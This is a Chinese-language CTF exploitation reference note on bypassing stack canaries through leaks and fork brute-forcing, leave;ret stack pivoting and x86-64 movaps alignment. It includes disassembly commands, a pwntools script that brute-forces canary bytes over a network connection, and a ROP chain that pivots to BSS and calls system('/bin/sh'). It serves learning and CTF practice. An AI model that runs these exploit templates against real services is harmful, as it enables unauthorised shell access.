---
id: stack-canary-bypass-and-pivot
title: "Canary 泄露/爆破、leave;ret 栈迁移与 movaps 对齐"
category: 02-Pwn
subcategory: stack
summary: "汇总 Canary 泄露与 fork 爆破、leave;ret 迁移及 x64 栈对齐排障。"
glibc_versions: ["any"]
arch: [amd64, i386]
platform: [linux]
primitives: [stack-overflow, stack-read, brute-force-oracle]
provides: [canary-bypass, stack-pivot]
mitigations_bypass: [canary, pie, nx]
reliability: medium
verified_on: []
tags: [stack-canary, fork-brute-force, leave-ret, stack-pivot, movaps, tls, fs-0x28, x86-64]
sources:
  - "D:/MyMarkdown/CTF-Resources/hacktricks/src/binary-exploitation/common-binary-protections-and-bypasses/stack-canaries/README.md"
  - "D:/MyMarkdown/CTF-Resources/hacktricks/src/binary-exploitation/common-binary-protections-and-bypasses/stack-canaries/bf-forked-stack-canaries.md"
  - "D:/MyMarkdown/CTF-Resources/ctf-wiki/docs/zh/docs/pwn/linux/user-mode/mitigation/canary.md"
  - "D:/MyMarkdown/CTF-Resources/hacktricks/src/binary-exploitation/stack-overflow/stack-pivoting.md"
---

## 精确特征 / 触发判据（版本差异矩阵、结构体偏移表、常量魔数、识别特征或前提条件）

Canary 是编译器和 glibc 协作放置的栈哨兵；函数入口把 TLS 中的 stack_guard 复制到栈帧，返回前与 TLS 原值比较，不同则调用 `__stack_chk_fail`。常见 x86-64 glibc 从 `fs:0x28` 读取，i386 常见为 `gs:0x14`，偏移属于 ABI/runtime 实现细节，必须反汇编确认。

| 项目 | x86-64 Linux/glibc | i386 Linux/glibc | 说明 |
|---|---|---|---|
| 典型长度 | 8 字节 | 4 字节 | 长度由 ABI/编译器和 runtime 决定 |
| TLS 引用 | `fs:0x28` | `gs:0x14` | GDB 中用 `p/x $fs_base` / `gs_base` 验证 |
| 内存端序 | little-endian | little-endian | 溢出从低地址向高地址覆盖 |
| 最低有效字节 | 常为 `0x00` | 常为 `0x00` | 用于截断 `strcpy`/`puts`，不可当作所有平台保证 |
| fork 爆破空间 | 剩余 7 字节，最多 1792 次 | 剩余 3 字节，最多 768 次 | 仅在子进程继承同一 guard、且未 `execve` 时成立 |

识别与定位：

```bash
readelf -Ws ./vuln | grep -E 'stack_chk|__libc_csu'
objdump -d -M intel ./vuln | grep -E 'fs:0x28|__stack_chk_fail'
gdb -q ./vuln -ex 'disassemble vulnerable_function' -ex 'quit'
# 在保护函数断点后：p/x $fs_base; x/gx $fs_base+0x28
```

典型序言/尾声：

```asm
mov rax, qword ptr fs:[0x28]
mov qword ptr [rbp-0x8], rax
; ... 返回前 ...
mov rdx, qword ptr [rbp-0x8]
xor rdx, qword ptr fs:[0x28]
je ok
call __stack_chk_fail@plt
```

触发爆破的关键前提是服务模型：父进程先 `fork()`，子进程直接处理请求，崩溃只杀死子进程，且父进程不重启。每次 `execve()` 都会重新初始化进程 guard；多线程共享同一进程地址空间，错误猜测会终止整个进程，通常没有逐字节 oracle。线程场景可研究的替代路线是 master-canary forging：当线程栈与静态 TLS/TCB 在同一映射内且中间没有 guard page 时，用超长栈溢出同时改写栈帧副本和 TLS 参考值；这是特定 glibc/架构布局，不是通用技巧。

## 核心原理与关键约束（只写决定成败的硬约束与绕过条件）

1. **泄露路线**：先获得在读 Canary 之前停止、且能输出栈内容的原语。`read` 指定长度但实际短读、未初始化栈读出、格式化字符串 `%p`/`%s` 都可能泄露。若 Canary 最低字节为 `0x00`，用 `strcpy`/`puts` 直接越过该字节会截断，需要先确认输入函数是否允许 NUL、以及能否只覆盖到最低字节前。
2. **两阶段覆盖**：阶段一只求泄露（保留原返回路径或重新进入漏洞函数），阶段二把原 Canary 原样放回再覆盖 saved RBP/RIP。Canary 位于“局部缓冲区向上、保存的 rbp/返回地址向下”的典型布局，但精确偏移由编译器和优化级别决定，`cyclic` 只能找 saved RIP，不能替代对 `fs:0x28` 存储位置的核对。
3. **fork 爆破**：以已恢复前缀构造等长输入，每次只追加一个候选字节，观察“程序继续进入下一阶段/保持连接/产生正常输出”的真 oracle。用固定错误候选先验证失败路径确实可区分；长度不足、提前遇到换行符、解析器先拒绝输入都会造成假成功。记录父进程代数，服务重启或提前 `execve` 会使前缀失效。
4. **PIE 的附带收益**：同一 fork 爆破原语可以继续爆破 saved RBP 和保存的 RIP；只能对确实指向主可执行文件的返回地址这样做，且要按“静态返回点偏移”反推 PIE 基址，再验证按页对齐。爆破 saved RBP 时错误猜测可能不会立刻崩溃，需延长超时并重复验证。
5. **栈迁移**：`leave; ret` 等价于 `mov rsp, rbp; pop rbp; ret`。若覆盖 saved RBP 为 `STAGE`、saved RIP 为 `leave_ret`，则 leave 把 RSP 设到 `STAGE`，弹出 8 字节到 RBP，随后 ret 从 `STAGE+8` 取第一个 ROP 地址。因此 `STAGE` 必须以“8 字节占位/下一帧 RBP”开头，再放 ROP 链。`STAGE` 必须在目标进程可写可读的映射内，通常来自 BSS、堆或泄露的栈地址。若函数用 `-fomit-frame-pointer` 编译、尾声只有 `add rsp, ...; ret`，则该迁移失效。
6. **x86-64 ABI 与 `movaps`**：System V AMD64 要求调用点处 `rsp % 16 == 0`，正常 `call` 后进入被调函数的 `rsp % 16 == 8`。ROP 用 `ret` 进入 `system` 时若 `rsp % 16 == 0`，libc 内部的 `movaps [rsp+...], xmm0` 可能触发 SIGSEGV。在 `system` 前插入一个仅含 `ret` 的 gadget 可将对齐翻转 8 字节；是否插入取决于链条当前对齐，不要无条件多加。GDB 在 `system` 入口查看 `$rsp & 0xf` / `x/i $pc` 定位 `movaps` 异常。
7. **CET/Shadow Stack**：若硬件或内核实际启用 shadow stack，普通 `leave; ret` 与 ROP 会在 RET 校验处失败；需要先确认 `/proc/cpuinfo`、ELF GNU property 及 loader 是否启用该特性，不能把 crasher 误判为对齐问题。

## 可直接改参的 Payload / 代码片段 / 命令（完整可改参的 C/Python/pwntools/Frida/GDB/HTTP 片段）

以下是可改参的 pwntools 骨架；`OFF_CANARY`、`OFF_RBP`、`CANARY_NUL`、`STAGE` 必须用目标二进制泄漏/调试得到。

```python
from pwn import *
context.binary = elf = ELF("./vuln", checksec=False)

HOST, PORT = "127.0.0.1", 1337
OFF_CANARY = 0x48          # bufsize 到 canary 的字节数，用 GDB/packet 实测
CANARY_NUL = True          # 反汇编确认最低字节是否为 0x00
STAGE = elf.bss() + 0x400  # 一个可写的迁移目标，或泄露的栈/堆地址

def conn():
    return remote(HOST, PORT)  # 本地调试改 process("./vuln")

def brute_one(payload, oracle, alphabet=b"\x00\x01\x02\x03\x04\x05\x06\x07"):
    for guess in range(256):
        io = conn()
        io.send(payload + bytes([guess]))
        data = io.recv(timeout=0.5)
        io.close()
        if oracle(data):
            return guess
    raise RuntimeError("no candidate; verify oracle and reachability")

# 需要真实的同代 fork oracle；此循环只展示“每字节一次猜测”的结构。
# for pos in range(1 if CANARY_NUL else 0, 8):
#     guess = brute_one(b"A"*OFF_CANARY + known, lambda d: b"OK" in d)
#     known += bytes([guess])
```

泄露后迁移到预置链（链需先写入 `STAGE`，例如通过 `read(0, STAGE, ...)`）：

```python
canary = u64(known.ljust(8, b"\0"))  # known：已恢复的 Canary 字节串
leave_ret = ROP(elf).find_gadget(["leave", "ret"]).address
stage_chain = flat([
    0x0,                        # leave 的 pop rbp 消费
    RET,                        # 需要时补齐 16 字节栈对齐
    pop_rdi, binsh,
    system,
])
payload  = b"A" * OFF_CANARY + p64(canary) + b"B" * 8
payload += flat([STAGE + 8, leave_ret])  # 保存的 RBP，保存的 RIP
# 先从另一个输入点把 stage_chain 写到 STAGE，再发送上面的 payload
```

`system` 前是否要 `RET` 用实测决定：在 `system` 首指令断下，若 `$rsp % 16 == 0` 则插入一个 `ret`；若已是 8，保持不动。此规则针对常规 libc 内部使用 SSE 的版本，其他组件可能有自己的入口约束。

## 失败模式与排障（列出最常见的 3~5 种翻车原因与直接修法）

| 症状 | 根因 | 直接修法 |
|---|---|---|
| fork 爆破始终找不到候选 | 父进程 `execve` 刷新 guard，或每次连接来自不同父进程；输入长度不足没有覆盖到 Canary | 在服务端确认 fork 路径和父进程存活；用错误字节确认崩溃；核对 `read` 返回值与长度前缀 |
| 爆破中途前缀失效或随机成功 | 多线程共享 guard、请求分发到多个父进程或重启；把“连接未断”误当成功 | 固定 worker/父进程代数；用唯一成功标志或下一阶段可解析输出做 oracle；失败后复测完整前缀 |
| 泄露正确但覆盖后仍崩在 `__stack_chk_fail` | Canary 字节序/长度错误、最低 `0x00` 被省略、偏移落在 saved RBP 之外、输入函数被 NUL 截断 | GDB 在比较指令和发生比较前 dump 栈帧；比较原值与副本；改用 `read`/长度前缀，而非 `gets`/`scanf` |
| 迁移到 BSS 后立刻 SIGSEGV | `STAGE` 只分配了链长度，却忽略 `leave` 先 `pop rbp` 的 8 字节；`STAGE` 地址不可写或链错位 | 把 `STAGE` 指向“占位 8 字节 + ROP 链”；检查映射权限；在 `ret` 前断下确认 `$rsp` 与 `$rip` |
| 崩在 libc 的 `movaps`/`system` 入口 | ROP 改变了栈对齐，或链条多用/少用一个 `ret` | GDB `b *system` 查看 `$rsp & 0xf`，只在入口为 0 时插入一个 `ret`；核对各 gadget 实际栈消耗 |
| 只改了 saved RBP 但没迁移成功 | 编译时省略帧指针，函数末尾不是 `leave; ret` | 反汇编确认尾声；改用 `pop rsp; ret`、`leave` 出现在其他函数或溢出控制其他寄存器 |
